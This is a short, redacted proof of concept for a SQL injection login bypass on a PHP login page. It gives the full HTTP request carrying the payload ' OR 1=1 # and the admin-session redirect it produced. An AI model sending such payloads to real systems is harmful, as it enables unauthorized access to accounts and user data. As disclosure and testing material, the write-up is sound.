# Redacted HTTP proof of concept

The source report captured a request and response from a third-party deployment. This transcript retains the request structure while replacing the host and session cookie. It contains no real user or financial records. Reproduce only on an installation you own or are authorized to test.

```http
POST /periksa_login.php HTTP/1.1
Host: example.invalid
Content-Type: application/x-www-form-urlencoded
Connection: close

username=%27+OR+1%3D1+%23&password=example
```

The username decodes to `' OR 1=1 #`. The `#` comments out the remaining password condition in the vulnerable SQL string. The source report recorded a response with this structure:

```http
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=[REDACTED]; path=/; secure
Location: admin/
```

The handler chooses the first returned account and sets the session role from that row. A different installation may redirect to `manajemen/` or another location if a different row is returned first. The original report then accessed the protected user list with the session, but its host, Cookie, and real user records are withheld here.

